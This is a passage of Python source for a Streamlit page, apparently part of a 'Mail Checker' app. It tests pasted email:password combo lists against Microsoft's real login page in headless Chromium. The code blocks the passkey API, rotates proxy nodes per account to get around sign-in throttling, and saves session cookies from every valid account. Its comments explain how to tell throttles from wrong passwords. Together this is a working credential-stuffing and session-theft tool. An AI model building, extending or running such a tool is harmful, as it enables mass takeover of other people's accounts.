# @@FILE pages/12_MS_Web.py blocks=20 version=v13.86
# @@BLOCK 000 FILE_HEADER deps=-
"""
pages/12_MS_Web.py - Microsoft account check by real web sign-in, with a live
trace, a proxy-health gate and the session it leaves behind.
=================================================================
WHY A WEB PAGE AND NOT IMAP
---------------------------
Basic auth for personal Microsoft mail is dead, so an IMAP attempt answers
"Basic authentication is disabled" for an account without an app password.
ms_oauth.py covers XOAUTH2. This page covers the other route: it drives the
real login page and reads the verdict off the page, then exports the cookies
that route produces.

THE PASSKEY, AND WHY THE FIRST BUILD FAILED
-------------------------------------------
The login page offers a passkey first and paints "Signing in with your
passkey... / Verifying ...". Behind that text it awaits
navigator.credentials.get(), and headless Chromium has no platform
authenticator to answer it, so the promise never settles and the password input
is never inserted. The block is at the API level, in an init script that runs
before any page script. The link click and the "Sign in another way" route are
kept as second and third layers.

A PASSKEY FAILURE IS NOT A WRONG PASSWORD
-----------------------------------------
"We couldn't sign you in" with a **Try again** button, and "Face, fingerprint,
PIN or security key", both appear AFTER a correct password. They say "try
again" and "passkey", and the rejection table used to hold "try again" - so a
passkey account was read as a bad password. It is its own signal now and the
flow recovers by taking the escape and re-entering the password. On one of those
screens the escape is a link, so it is searched as a button, a link, then text.

A THROTTLE IS NOT A WRONG PASSWORD EITHER
-----------------------------------------
"We can't sign you in - You've used an incorrect account or password too many
times" is a RATE LIMIT. It carries the bare word "incorrect", which the
rejection table matched, so a throttled account was read as invalid AND
retried - two more attempts against a counter already full. It has its own
status now, is never retried, and is not proved on a mailbox it cannot open.

PROOF, NOT OPTIMISM
-------------------
A submit is not a verdict. Every outcome except a rejection opens the mailbox,
and only a mailbox that shows a signed-in marker and HOLDS it returns valid. The
goto retries, because a navigation fired mid-redirect aborts.

OWA CAN ALSO BOUNCE TO A MARKETING PAGE
---------------------------------------
When its silent auth answers interaction_required, the mail URL lands on
www.microsoft.com/microsoft-365/outlook and never grows a mailbox. That is named
as an interstitial, retried once, then failed fast.

THE PROXY GATE, IN THE SLIDE-OUT
--------------------------------
Every proxy control lives in the sidebar: source, paste, sticky, the gate, the
floors, the force override and the probe. TCP over the whole pool, then a real
HTTPS request through a sampled slice of the survivors. A dead pool, a thin
pool, or a sample that cannot proxy at all blocks the start. Direct is never
blocked.

NODES ROTATE PER ACCOUNT
------------------------
A proxy is fixed at browser launch, so a browser is launched per account. A
transport failure is retried on another node before it is recorded.

THE LIVE TRACE, AND WHY IT USED TO STALL
----------------------------------------
The run's callbacks fire on worker threads, and a bare thread has no Streamlit
script context - every widget write from there was dropped silently. A single
painter thread owns every widget write: the workers enqueue, the painter drains
and repaints on a throttle, with the main thread's context attached. The same
painter feeds the live inspector strip.

EVERYTHING SURVIVES A RELOAD
----------------------------
A browser refresh is a new Streamlit session, so session_state is gone. Every
control value, the combos, the outputs, the trace and the inspector options are
mirrored to `ms_web_state.json` under this passkey's own prefix and restored on
load. Each group has its own clear button, plus a clear-everything.

THE INSPECTOR
-------------
Section 11 is a headless DevTools, off unless switched on, and it runs DURING a
normal batch. You choose which streams to record (console, network, elements,
sources, resources - the first three are on) and which FINAL STATUSES deserve
screenshots (Valid, 2FA, Invalid, Locked, Error, or none). Shots are written as
they happen so the live strip can show them, then pruned for accounts that do
not qualify.

WHAT IS WRITTEN, AND WHERE
--------------------------
Nothing for a failed account. A valid one writes four session files under this
passkey's own prefix in <hash>_ms_cookies/. The trace goes to
<hash>_ms_web_trace.log. Inspector bundles go under <hash>_ms_cookies/debug/.
Two people on one deployment share neither.
"""

import importlib
import json
import os
import queue
import sys
import threading
import time
from datetime import datetime

import streamlit as st
# @@END 000 FILE_HEADER

# @@BLOCK 001 PAGE_CONFIG deps=000
st.set_page_config(page_title="MS Web Checker - Mail Checker",
                   page_icon="\U0001f511", layout="wide",
                   initial_sidebar_state="collapsed")
# @@END 001 PAGE_CONFIG

# @@BLOCK 002 SYSPATH deps=000
THIS_DIR = os.path.dirname(os.path.abspath(__file__))
APP_DIR = os.path.dirname(THIS_DIR)
if APP_DIR not in sys.path:
    sys.path.insert(0, APP_DIR)
# @@END 002 SYSPATH

# @@BLOCK 003 THEME deps=002
_TH_DEFAULTS = {
    "bg": "#0b1020", "panel": "#141b30", "text": "#e6ebff",
    "accent": "#8b5cf6", "accent2": "#22d3ee", "g1": "#667eea", "g2": "#764ba2",
}


def _theme():
    base = dict(_TH_DEFAULTS)
    try:
        import auth
        p = auth.user_file("theme.json")
        if os.path.exists(p):
            with open(p, encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                base.update({k: v for k, v in data.items()
                             if k in base and isinstance(v, str)})
    except Exception:
        pass
    return base


_TH = _theme()
# @@END 003 THEME

# @@BLOCK 004 CSS deps=003
_CSS_TMPL = """
<style>
    .mw-hero {
        background: linear-gradient(135deg, __G1__ 0%, __G2__ 100%);
        padding: 18px 24px; border-radius: 14px; margin-bottom: 14px;
        border: 1px solid rgba(255,255,255,.12);
    }
    .mw-hero h1 { color: #fff !important; margin: 0; font-size: 1.45rem; font-weight: 800; }
    .mw-hero p { color: rgba(255,255,255,.93) !important; margin: 6px 0 0 0; font-size: .84rem; }
    .block-container, [data-testid="stMainBlockContainer"] {
        padding-top: 1.2rem !important; padding-bottom: 2rem !important;
        max-width: 1150px !important;
    }
    @media (max-width: 820px) {
        .block-container, [data-testid="stMainBlockContainer"] {
            padding-top: .55rem !important; padding-left: .7rem !important;
            padding-right: .7rem !important;
        }
        .mw-hero h1 { font-size: 1.15rem !important; }
    }
</style>
"""


def _css():
    return _CSS_TMPL.replace("__G1__", _TH["g1"]).replace("__G2__", _TH["g2"])


st.markdown(_css(), unsafe_allow_html=True)
# @@END 004 CSS

# @@BLOCK 005 HERO_GATE deps=004
st.markdown(
    '<div class="mw-hero"><h1>\U0001f511 Microsoft Web Checker</h1>'
    '<p>Signs in the way you do, with the passkey blocked at the API so the '
    'password form is the first thing painted. Every step is on the live trace.</p>'
    '</div>', unsafe_allow_html=True)

import auth

if not hasattr(auth, "fit_panel"):
    auth = importlib.reload(auth)

import audit_log as _audit

if not (hasattr(_audit, "page") and hasattr(_audit, "install")):
    try:
        _audit = importlib.reload(_audit)
    except Exception:
        pass
audit_log = _audit

if hasattr(audit_log, "page"):
    audit_log.page("pages/12_MS_Web.py")

if hasattr(audit_log, "install"):
    audit_log.install(st, "pages/12_MS_Web.py")

auth.require(st, "Unlock MS Web Checker")

auth.page_gate(st, os.path.basename(__file__), "MS Web Checker")

auth.fit(st)                        # CSS only, before the first widget

auth.fit_panel(st)                  # the controls; collapsed until tapped

auth.admin_panel(st)                # the keyring, after the gate

_TH = _theme()
st.markdown(_css(), unsafe_allow_html=True)
# @@END 005 HERO_GATE

# @@BLOCK 006 MODULE_STATE deps=005
import ms_web

# Stale-module guard: test names only the CURRENT module has.
if not (hasattr(ms_web, "run_batch") and hasattr(ms_web, "BLOCK_PASSKEY_JS")
        and hasattr(ms_web, "probe_proxies") and hasattr(ms_web, "pool_health")
        and hasattr(ms_web, "gate_pool") and hasattr(ms_web, "webshare_pull")
        and hasattr(ms_web, "probe_connect") and hasattr(ms_web, "inspect_one")
        and hasattr(ms_web, "zip_bundle") and hasattr(ms_web, "list_bundles")
        and hasattr(ms_web, "DEFAULT_CAPTURES") and hasattr(ms_web, "_THROTTLE")):
    ms_web = importlib.reload(ms_web)

_OWNER_KEY = "_mw_owner"
_RESULTS_KEY = "_mw_results"
_STOP_KEY = "_mw_stop"
_TRACE_KEY = "_mw_trace"
_TRACE_LOCK = "_mw_trace_lock"
_PROBE_KEY = "_mw_probe"
_HEALTH_KEY = "_mw_health"
_INSPECT_KEY = "_mw_inspect"
_TRACE_MAX = 3000

# ---- reload persistence -------------------------------------------------
_STATE_NAME = "ms_web_state.json"
_PERSIST_KEYS = (
    "_mw_paste", "_mw_src", "_mw_proxies", "_mw_sticky", "_mw_gate",
    "_mw_min_alive", "_mw_min_frac", "_mw_force", "_mw_workers", "_mw_mode",
    "_mw_show_trace", "_mw_levels", "_mw_follow", "_mw_ws", "_mw_ws_notes",
    "_mw_debug", "_mw_dbg_capture", "_mw_dbg_shots", "_mw_dbg_shots_max",
    "_mw_dbg_only", "_mw_dbg_combo", "_mw_dbg_click",
)
_TRACE_SAVE = 800


def _owner():
    try:
        return os.path.basename(auth.user_file("")) or ""
    except Exception:
        return ""


def _state_path():
    try:
        return auth.user_file(_STATE_NAME)
    except Exception:
        return ""


def _save_state():
    """Mirror the persisted keys to disk. Never raises."""
    path = _state_path()
    if not path:
        return
    blob = {}
    for k in _PERSIST_KEYS:
        if k in st.session_state:
            blob[k] = st.session_state.get(k)
    res = st.session_state.get(_RESULTS_KEY)
    if isinstance(res, list):
        blob[_RESULTS_KEY] = [{k: v for k, v in r.items() if k != "storage_state"}
                              for r in res]
    tr = st.session_state.get(_TRACE_KEY)
    if isinstance(tr, list):
        blob[_TRACE_KEY] = tr[-_TRACE_SAVE:]
    try:
        folder = os.path.dirname(path)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(blob, fh)
    except Exception:
        pass


def _load_state():
    """Restore the persisted keys. Only fills what is missing."""
    path = _state_path()
    if not path or not os.path.exists(path):
        return
    try:
        with open(path, encoding="utf-8") as fh:
            blob = json.load(fh)
    except Exception:
        return
    if not isinstance(blob, dict):
        return
    for k, v in blob.items():
        if (k in _PERSIST_KEYS or k in (_RESULTS_KEY, _TRACE_KEY)) \
                and k not in st.session_state:
            st.session_state[k] = v


def _forget(keys):
    for k in keys:
        st.session_state.pop(k, None)


def _clear(which):
    """Clear one saved group, or everything."""
    if which in ("combos", "all"):
        _forget(("_mw_paste",))
    if which in ("proxies", "all"):
        _forget(("_mw_proxies", "_mw_ws", "_mw_ws_notes", "_HEALTH_KEY"))
        st.session_state.pop(_HEALTH_KEY, None)
    if which in ("settings", "all"):
        _forget(("_mw_sticky", "_mw_gate", "_mw_min_alive", "_mw_min_frac",
                 "_mw_force", "_mw_workers", "_mw_mode", "_mw_show_trace",
                 "_mw_levels", "_mw_follow"))
    if which in ("inspector", "all"):
        _forget(("_mw_debug", "_mw_dbg_capture", "_mw_dbg_shots",
                 "_mw_dbg_shots_max", "_mw_dbg_only", "_mw_dbg_combo",
                 "_mw_dbg_click", _INSPECT_KEY))
    if which in ("results", "all"):
        _forget((_RESULTS_KEY,))
    if which in ("trace", "all"):
        _forget((_TRACE_KEY,))
    if which == "all":
        _forget(_PERSIST_KEYS)
    _save_state()


_owner = _owner()
if st.session_state.get(_OWNER_KEY) != _owner:
    st.session_state[_OWNER_KEY] = _owner
    for _k in (_RESULTS_KEY, _STOP_KEY, _TRACE_KEY, _PROBE_KEY, _HEALTH_KEY,
               _INSPECT_KEY):
        st.session_state.pop(_k, None)
    _load_state()

if not isinstance(st.session_state.get(_TRACE_KEY), list):
    st.session_state[_TRACE_KEY] = []
if not isinstance(st.session_state.get(_TRACE_LOCK), type(threading.Lock())):
    st.session_state[_TRACE_LOCK] = threading.Lock()


@st.cache_resource(show_spinner=False)
def _ensure_chromium():
    return ms_web.chromium_ready(install=True)


def _out_dir():
    """Cookie directory for this passkey, resolved on THIS thread."""
    try:
        return os.path.dirname(auth.user_file(os.path.join("ms_cookies", "x")))
    except Exception:
        return "ms_cookies"


def _debug_root():
    return os.path.join(_out_dir(), "debug")


def _trace_file():
    try:
        return auth.user_file("ms_web_trace.log")
    except Exception:
        return "ms_web_trace.log"


def _ledger(action, note, n=0):
    try:
        if hasattr(audit_log, "note"):
            audit_log.note(st, action, note, count=n)
        elif hasattr(audit_log, "flash"):
            audit_log.flash(st, "OK", "%s: %s" % (action, note))
    except Exception:
        pass
# @@END 006 MODULE_STATE

# @@BLOCK 007 DESCRIPTION deps=006
st.markdown("### 1. Read this once")
with st.expander("\U0001f4d6 What the passkey does, how it is blocked, and what "
                 "the files are for", expanded=False):
    st.markdown(
        "**Why not IMAP.** Microsoft switched off basic auth for personal mail. "
        "An IMAP attempt answers *Basic authentication is disabled* even on a "
        "correct password. This page drives `login.live.com` instead.\n\n"
        "**How the passkey is blocked.** Not by clicking. The login page awaits "
        "`navigator.credentials.get()`, which never settles in a headless browser "
        "with no platform authenticator - so the password field is never inserted "
        "and the screen sits on *Verifying*. An init script runs before any page "
        "script: the platform authenticator reports unavailable and "
        "`credentials.get()` rejects at once.\n\n"
        "**If the passkey still fails.** *We couldn't sign you in* with a **Try "
        "again** button, or *Face, fingerprint, PIN or security key*, is the "
        "passkey being refused - not the password. The flow takes the escape and "
        "re-enters the password itself, up to twice. The escape is a link on one "
        "of those screens, so it is searched as a button, a link, then text.\n\n"
        "**If the account is throttled.** *We can't sign you in - You've used an "
        "incorrect account or password too many times* is a rate limit, not a "
        "rejection. It is its own verdict, it is never retried, and it is not "
        "proved on a mailbox it cannot open. Six accounts on one password from one "
        "IP inside a quarter of an hour will trip it.\n\n"
        "**The proof.** A submit is not a verdict. Every outcome except a "
        "rejection opens the mailbox, and only a mailbox that shows a signed-in "
        "marker and holds it returns **valid**. The goto retries, because a "
        "navigation fired mid-redirect aborts.\n\n"
        "**The marketing bounce.** When OWA's silent auth answers "
        "*interaction_required* the tab lands on a microsoft.com page that never "
        "becomes a mailbox. Named, retried once, failed fast.\n\n"
        "**The proxy gate** lives in the slide-out. TCP over the pool, then a real "
        "HTTPS request through a sample of the survivors. A dead pool, a thin "
        "pool, or a sample that cannot proxy at all refuses to start.\n\n"
        "**Everything survives a reload.** Every control, the combos, the outputs, "
        "the trace and the inspector options are saved under your own prefix and "
        "restored on load, with a clear button per group at the bottom.\n\n"
        "**Limits.** Keep workers at 2-3. 2FA accounts correctly return **2FA**: "
        "the password is proven, the factor cannot be answered headlessly."
    )
# @@END 007 DESCRIPTION

# @@BLOCK 008 INPUT deps=007
st.markdown("### 2. Accounts")
st.caption("One `email:password` per line. Duplicates and blank lines are dropped.")

_paste = st.text_area("Combos", height=170, key="_mw_paste",
                      value=st.session_state.get("_mw_paste", ""),
                      placeholder="someone@outlook.com:Password1\nother@hotmail.com:Password2")


def _parse(raw):
    seen, out = set(), []
    for line in (raw or "").splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        email, password = line.split(":", 1)
        email = email.strip()
        if not email or not password:
            continue
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        out.append((email, password))
    return out


_accounts = _parse(_paste)
st.caption("**%d** usable combo(s)." % len(_accounts))
# @@END 008 INPUT

# @@BLOCK 009 PROXY deps=008
# Every proxy control lives in the slide-out so the page body stays readable.
with st.sidebar:
    st.markdown("#### Proxies")
    st.caption("Reuse the pool the app already built, or take the deployment "
               "secrets. Direct is fine for a handful of accounts.")

    PROXY_FILE = "proxies.txt"
    SRC_SECRET_FILE = "proxies_secret.txt"
    SRC_CUSTOM_FILE = "proxies_custom.txt"
    ALL_FILE = "proxies_all.txt"

    _SOURCES = ("Direct (my IP)", "Merged pool (proxies.txt)",
                "Provider list (proxies_secret.txt)",
                "My pasted list (proxies_custom.txt)",
                "Raw fetched pool (proxies_all.txt)", "Paste below",
                "Deployment secrets")

    def _user_lines(name):
        for cand in (auth.user_file(name), name):
            try:
                if os.path.exists(cand):
                    with open(cand, encoding="utf-8", errors="ignore") as fh:
                        return [l.strip() for l in fh
                                if l.strip() and not l.strip().startswith("#")]
            except Exception:
                continue
        return []

    def _secret_value(name):
        try:
            val = st.secrets.get(name)
            if val:
                return val
        except Exception:
            pass
        try:
            return os.getenv(name)
        except Exception:
            return None

    def _as_lines(raw):
        if not raw:
            return []
        if isinstance(raw, str):
            return [x.strip() for x in raw.splitlines() if x.strip()]
        try:
            return [str(x).strip() for x in raw if str(x).strip()]
        except Exception:
            return []

    _oxy = _as_lines(_secret_value("OXYLABS_BASE")) or _as_lines(
        _secret_value("OXYLABS_PROXIES"))
    _ws_keys = _as_lines(_secret_value("WEBSHARE_KEYS"))

    _src_saved = st.session_state.get("_mw_src", _SOURCES[0])
    _src = st.radio("Proxy source", _SOURCES, key="_mw_src",
                    index=_SOURCES.index(_src_saved) if _src_saved in _SOURCES
                    else 0)

    if _src == "Paste below":
        st.text_area("Proxy lines", height=110, key="_mw_proxies",
                     value=st.session_state.get("_mw_proxies", ""),
                     placeholder="host:port\nuser:pass@host:port")
    elif _src == "Deployment secrets":
        st.caption("Oxylabs lines: **%d**. Webshare keys: **%d**."
                   % (len(_oxy), len(_ws_keys)))
        _pull = st.button("Pull Webshare lines", width="stretch",
                          disabled=not _ws_keys,
                          help="Calls the Webshare proxy list API with each key. "
                               "Listing only - the gate and the browser test them.")
        if _pull:
            with st.spinner("pulling %d key(s)" % len(_ws_keys)):
                _pulled, _notes = ms_web.webshare_pull(_ws_keys)
            st.session_state["_mw_ws"] = _pulled
            st.session_state["_mw_ws_notes"] = _notes
            st.success("%d line(s) pulled." % len(_pulled))
        _ws_cached = st.session_state.get("_mw_ws") or []
        _ws_notes = st.session_state.get("_mw_ws_notes") or []
        if _ws_notes:
            st.caption("  \u00b7  ".join(_ws_notes))
        if not _ws_cached:
            st.caption("Press **Pull Webshare lines** - the keys are API tokens.")
    elif _src in ("Merged pool (proxies.txt)", "Provider list (proxies_secret.txt)",
                  "My pasted list (proxies_custom.txt)",
                  "Raw fetched pool (proxies_all.txt)"):
        _name = {"Merged pool (proxies.txt)": PROXY_FILE,
                 "Provider list (proxies_secret.txt)": SRC_SECRET_FILE,
                 "My pasted list (proxies_custom.txt)": SRC_CUSTOM_FILE,
                 "Raw fetched pool (proxies_all.txt)": ALL_FILE}[_src]
        _n_have = len(_user_lines(_name))
        if _n_have:
            st.caption("Using **%d** line(s) from `%s`." % (_n_have, _name))
        else:
            st.warning("`%s` is empty for this passkey." % _name)

    if _src == "Merged pool (proxies.txt)":
        _pool_lines = _user_lines(PROXY_FILE)
    elif _src == "Provider list (proxies_secret.txt)":
        _pool_lines = _user_lines(SRC_SECRET_FILE)
    elif _src == "My pasted list (proxies_custom.txt)":
        _pool_lines = _user_lines(SRC_CUSTOM_FILE)
    elif _src == "Raw fetched pool (proxies_all.txt)":
        _pool_lines = _user_lines(ALL_FILE)
    elif _src == "Paste below":
        _pool_lines = [l.strip() for l in
                       (st.session_state.get("_mw_proxies") or "").splitlines()
                       if l.strip()]
    elif _src == "Deployment secrets":
        _pool_lines = list(_oxy) + list(st.session_state.get("_mw_ws") or [])
    else:
        _pool_lines = []

    _good_pool, _bad_pool = ms_web.clean_proxies(_pool_lines)
    if _bad_pool:
        st.caption("\u26a0 %d line(s) do not parse: %s"
                   % (len(_bad_pool), ", ".join(_bad_pool[:3])))

    _sticky = st.toggle("One proxy per account", key="_mw_sticky",
                        value=bool(st.session_state.get("_mw_sticky", False)),
                        help="On: an account keeps the same node for its whole "
                             "check. Off: the node rotates per account.")
    st.caption("**%d** usable line(s) in play." % len(_good_pool))
# @@END 009 PROXY

# @@BLOCK 010 POOL_GATE deps=009
with st.sidebar:
    st.markdown("#### Proxy health gate")
    st.caption("TCP over the whole pool, then a real HTTPS request through a "
               "sample of the survivors. A dead, thin or non-proxying pool "
               "blocks the run. Direct is never blocked.")

    _gate_on = st.toggle("Gate the run", key="_mw_gate",
                         value=bool(st.session_state.get("_mw_gate", True)),
                         help="Off: the run starts on whatever the pool is.")
    _min_alive = st.number_input(
        "Minimum alive", 1, 200, key="_mw_min_alive",
        value=int(st.session_state.get("_mw_min_alive") or ms_web.GATE_MIN_ALIVE))
    _min_frac = st.slider(
        "Minimum alive share (%)", 0, 100, key="_mw_min_frac", step=5,
        value=int(st.session_state.get("_mw_min_frac")
                  if st.session_state.get("_mw_min_frac") is not None
                  else int(ms_web.GATE_MIN_FRACTION * 100)))

    _health_box = st.empty()

    def _render_health():
        health = st.session_state.get(_HEALTH_KEY) or {}
        if not health:
            _health_box.caption("Not probed yet.")
            return
        ok, code, msg = ms_web.gate_pool(health, _min_alive, _min_frac / 100.0)
        if code == "direct":
            _health_box.info("Direct - %s." % msg)
        elif ok:
            _health_box.success("Pool passes - %s." % msg)
        else:
            _health_box.error("Pool BLOCKS the run - %s." % msg)
        rows = health.get("rows") or []
        if rows:
            _health_box.dataframe(
                [{"proxy": r[0], "ok": r[1], "note": r[2]} for r in rows],
                width="stretch", height=200, hide_index=True)
        conn = health.get("connect") or []
        if conn:
            _health_box.caption("HTTPS sample: **%d of %d** carried a request."
                                % (health.get("connect_alive") or 0, len(conn)))

    _render_health()

    _probe_now = st.button("Probe the pool now", width="stretch",
                           disabled=not _good_pool)
    _force = st.toggle("Start anyway when blocked", key="_mw_force",
                       value=bool(st.session_state.get("_mw_force", False)),
                       help="The gate still runs and reports, but a block no "
                            "longer stops the run.")

    if _probe_now:
        with st.spinner("probing %d line(s)" % len(_good_pool)):
            _health = ms_web.pool_health(_good_pool)
        st.session_state[_HEALTH_KEY] = _health
        _ok, _code, _msg = ms_web.gate_pool(_health, _min_alive, _min_frac / 100.0)
        _ledger("ms-web gate", "%s: %s" % (_code, _msg),
                n=_health.get("total") or 0)
        _render_health()
# @@END 010 POOL_GATE

# @@BLOCK 011 SETTINGS deps=010
st.markdown("### 3. Run settings")

_ready, _ready_note = _ensure_chromium()
if not _ready:
    st.warning("Chromium is not ready: %s. Press the button below, then reload."
               % _ready_note)
    if st.button("Install Chromium now", width="stretch"):
        _ensure_chromium.clear()
        _ok, _note = ms_web.chromium_ready(install=True)
        st.success(_note) if _ok else st.error(_note)

_s1, _s2 = st.columns([0.5, 0.5])
with _s1:
    _workers = st.slider("Workers", 1, 4, key="_mw_workers", step=1,
                         value=int(st.session_state.get("_mw_workers") or 2),
                         help="One browser per account, one fresh context. 2-3 "
                              "is the sweet spot.")
with _s2:
    _MODES = ("Password only (block)", "Allow passkey")
    _mode_saved = st.session_state.get("_mw_mode", _MODES[0])
    _mode_label = st.radio("Passkey mode", _MODES, key="_mw_mode",
                           index=_MODES.index(_mode_saved)
                           if _mode_saved in _MODES else 0,
                           help="Password only installs the API shim so the "
                                "password form is painted at once. Allow passkey "
                                "drops the shim and uses a virtual authenticator.")

_mode = "passkey" if _mode_label == "Allow passkey" else "block"

st.caption("Cookies and the trace land in your own folder: `%s/`" % _out_dir())
# @@END 011 SETTINGS

# @@BLOCK 012 TRACE deps=011
st.markdown("### 4. Live trace")
st.caption("Everything the run touches, as it touches it. Newest last. Mirrored "
           "to `ms_web_trace.log` under your prefix.")

_tc1, _tc2, _tc3 = st.columns([0.34, 0.33, 0.33])
with _tc1:
    _trace_on = st.toggle("Show trace", key="_mw_show_trace",
                          value=bool(st.session_state.get("_mw_show_trace", True)))
with _tc2:
    _LEVELS = ("STEP", "CLICK", "NAV", "DOM", "WARN", "OK", "BAD")
    _lv = st.session_state.get("_mw_levels")
    _trace_levels = st.multiselect("Levels", _LEVELS, key="_mw_levels",
                                   default=_lv if isinstance(_lv, list)
                                   else ["STEP", "CLICK", "NAV", "WARN", "OK",
                                         "BAD"])
with _tc3:
    _autoscroll = st.toggle("Follow the tail", key="_mw_follow",
                            value=bool(st.session_state.get("_mw_follow", True)))

_trace_box = st.empty()


def _render_trace():
    rows = st.session_state.get(_TRACE_KEY) or []
    if _trace_levels:
        rows = [r for r in rows if r.split("[")[-1].split("]")[0].strip()
                in _trace_levels]
    if not rows:
        _trace_box.caption("Nothing traced yet.")
        return
    tail = rows[-400:] if _autoscroll else rows[:400]
    _trace_box.code("\n".join(tail), language="text")


if _trace_on:
    _render_trace()

_tf1, _tf2 = st.columns(2)
with _tf1:
    st.download_button(
        "\u2b07 Download the trace",
        data=("\n".join(st.session_state.get(_TRACE_KEY) or []) + "\n").encode("utf-8"),
        file_name="ms_web_trace_%s.log" % datetime.now().strftime("%Y%m%d_%H%M%S"),
        mime="text/plain", width="stretch",
        disabled=not (st.session_state.get(_TRACE_KEY) or []))
with _tf2:
    if st.button("Clear the trace", width="stretch",
                 disabled=not (st.session_state.get(_TRACE_KEY) or [])):
        _clear("trace")
        st.rerun()
# @@END 012 TRACE

# @@BLOCK 013 RUN deps=012
st.markdown("### 5. Run")

# Inspector settings live in section 10, which runs AFTER this block, but a
# widget's value is already in session_state by the time the rerun reaches here.
_inspect_on = bool(st.session_state.get("_mw_debug"))
_inspect_caps = st.session_state.get("_mw_dbg_capture") or list(
    ms_web.DEFAULT_CAPTURES)
_inspect_statuses = st.session_state.get("_mw_dbg_shots")
if _inspect_statuses is None:
    _inspect_statuses = list(ms_web.DEFAULT_SHOT_STATUSES)
_inspect_max = int(st.session_state.get("_mw_dbg_shots_max") or 10)
_inspect_only = None
_only_raw = (st.session_state.get("_mw_dbg_only") or "").strip()
if _only_raw:
    _inspect_only = [x.strip() for x in _only_raw.splitlines() if x.strip()]

_inspect_cfg = {"on": _inspect_on, "capture": _inspect_caps,
                "shot_statuses": _inspect_statuses, "max_shots": _inspect_max,
                "only": _inspect_only, "root": _debug_root()}

_r1, _r2 = st.columns([0.6, 0.4])
with _r1:
    _go = st.button("\U0001f511 Check accounts", type="primary", width="stretch",
                    disabled=not _accounts or not _ready)
with _r2:
    _stop_clicked = st.button("\u23f9 Stop", width="stretch",
                              disabled=not st.session_state.get(_STOP_KEY))

if _stop_clicked:
    _ev = st.session_state.get(_STOP_KEY)
    if _ev is not None:
        _ev.set()
    st.info("Stop asked. Accounts in flight finish their current step.")

if _go:
    _blocked = False
    if _gate_on and _good_pool:
        with st.spinner("gate: screening %d proxy line(s)" % len(_good_pool)):
            _health = ms_web.pool_health(_good_pool)
        st.session_state[_HEALTH_KEY] = _health
        _gate_ok, _gate_code, _gate_msg = ms_web.gate_pool(
            _health, _min_alive, _min_frac / 100.0)
        _render_health()
        _ledger("ms-web gate", "%s: %s" % (_gate_code, _gate_msg),
                n=_health.get("total") or 0)
        if not _gate_ok:
            _blocked = True
            st.error("The proxy gate blocked the run - %s." % _gate_msg)
            if _force:
                st.warning("Start anyway is on, so the run continues.")
    if not _blocked or _force:
        _stop = threading.Event()
        st.session_state[_STOP_KEY] = _stop
        _trace = st.session_state.setdefault(_TRACE_KEY, [])
        _tlock = st.session_state[_TRACE_LOCK]
        _dir = _out_dir()
        _tpath = _trace_file()

        _bar = st.progress(0.0, text="starting")
        _live = st.empty()
        _live_inspect = st.empty()

        # THE PAINTER. Worker threads have no script context, so every widget
        # write from a callback used to be dropped. One thread owns them all.
        _events = queue.Queue()
        _paint_stop = threading.Event()
        _paint_state = {"last_trace": 0.0}
        _ctx = None
        try:
            from streamlit.runtime.scriptrunner import (
                get_script_run_ctx, add_script_run_ctx)
            _ctx = get_script_run_ctx()
        except Exception:
            get_script_run_ctx = add_script_run_ctx = None

        def _paint_loop():
            if _ctx is not None and add_script_run_ctx is not None:
                try:
                    add_script_run_ctx(threading.current_thread(), _ctx)
                except Exception:
                    pass
            while not _paint_stop.is_set():
                try:
                    item = _events.get(timeout=0.25)
                except queue.Empty:
                    continue
                if item is None:
                    break
                kind = item[0]
                try:
                    if kind == "trace":
                        now = time.time()
                        if now - _paint_state["last_trace"] < 0.4:
                            continue
                        _paint_state["last_trace"] = now
                        if _trace_on:
                            _render_trace()
                    elif kind == "progress":
                        _done, _total, _text = item[1], item[2], item[3]
                        _bar.progress(min(1.0, _done / float(_total or 1)),
                                      text=_text)
                        _live.caption(_text)
                    elif kind == "inspect":
                        _who, _msg, _shot = item[1], item[2], item[3]
                        if _shot:
                            try:
                                with open(_shot, "rb") as _fh:
                                    _live_inspect.image(
                                        _fh.read(),
                                        caption="%s - %s" % (_who, _msg),
                                        width=560)
                            except Exception:
                                _live_inspect.caption("%s - %s" % (_who, _msg))
                        else:
                            _live_inspect.caption("inspecting `%s` - %s"
                                                  % (_who, _msg))
                except Exception:
                    pass

        _painter = threading.Thread(target=_paint_loop, daemon=True)
        _painter.start()

        def _trace_cb(level, msg, who, line):
            with _tlock:
                _trace.append(line)
                if len(_trace) > _TRACE_MAX:
                    del _trace[:len(_trace) - _TRACE_MAX]
            _events.put(("trace",))

        def _progress(done, total, email, status):
            _events.put(("progress", done, total,
                         "%d / %d - %s (%s)" % (done, total, email, status)))

        def _inspect_note(email, msg, shot):
            _events.put(("inspect", email, msg, shot))

        try:
            _rows = ms_web.run_batch(
                _accounts, workers=_workers, proxies=_good_pool, mode=_mode,
                sticky=_sticky, out_dir=_dir, progress=_progress, stop=_stop,
                trace=_trace_cb, trace_path=_tpath,
                inspect=_inspect_cfg, inspect_note=_inspect_note)
        except Exception as _exc:
            _rows = []
            st.error("The run itself raised: %s: %s" % (type(_exc).__name__, _exc))

        _paint_stop.set()
        _events.put(None)
        try:
            _painter.join(2.0)
        except Exception:
            pass

        st.session_state[_RESULTS_KEY] = _rows
        _bar.progress(1.0, text="finished")
        _counts = {}
        for _r in _rows:
            _counts[_r.get("status")] = _counts.get(_r.get("status"), 0) + 1
        _ledger("ms-web", "ran %d, valid %d"
                % (len(_rows), _counts.get("valid", 0)), n=len(_rows))
        _save_state()
        st.success("Finished. %d account(s): %s"
                   % (len(_rows), ", ".join("%s %d" % (k, v)
                                            for k, v in sorted(_counts.items()))))
        _render_trace()
# @@END 013 RUN

# @@BLOCK 014 RESULTS deps=013
_rows = st.session_state.get(_RESULTS_KEY) or []

st.markdown("### 6. Results")
if _rows:
    _n = {}
    for _r in _rows:
        _n[_r.get("status")] = _n.get(_r.get("status"), 0) + 1
    _m = st.columns(6)
    _m[0].metric("Valid", _n.get("valid", 0))
    _m[1].metric("2FA", _n.get("twofa", 0))
    _m[2].metric("Invalid", _n.get("invalid", 0))
    _m[3].metric("Locked", _n.get("locked", 0))
    _m[4].metric("Throttled", _n.get("throttle", 0))
    _m[5].metric("Error", _n.get("error", 0) + _n.get("unknown", 0))

    st.dataframe(
        [{"email": r.get("email"), "status": r.get("status"),
          "detail": r.get("detail"), "cookies": len(r.get("cookies") or []),
